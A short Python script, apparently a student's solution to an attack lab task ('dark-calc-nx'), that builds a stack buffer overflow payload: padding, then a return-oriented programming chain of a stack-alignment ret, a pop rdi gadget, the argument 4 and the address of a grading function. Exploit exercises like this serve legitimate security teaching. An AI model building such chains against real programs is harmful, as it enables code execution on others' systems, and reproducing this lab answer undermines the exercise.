#!/usr/bin/env python3
"""Task 3: build the payload for attack/dark-calc-nx.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys

payload  = b"A" * 24
payload += b"\x34\x1a\x40\x00\x00\x00\x00\x00"   # ret（栈对齐）
payload += b"\x33\x1a\x40\x00\x00\x00\x00\x00"   # pop rdi; ret
payload += b"\x04\x00\x00\x00\x00\x00\x00\x00"   # rdi = 4
payload += b"\x78\x19\x40\x00\x00\x00\x00\x00"   # grade_eval
payload += b"\n"

sys.stdout.buffer.write(payload)
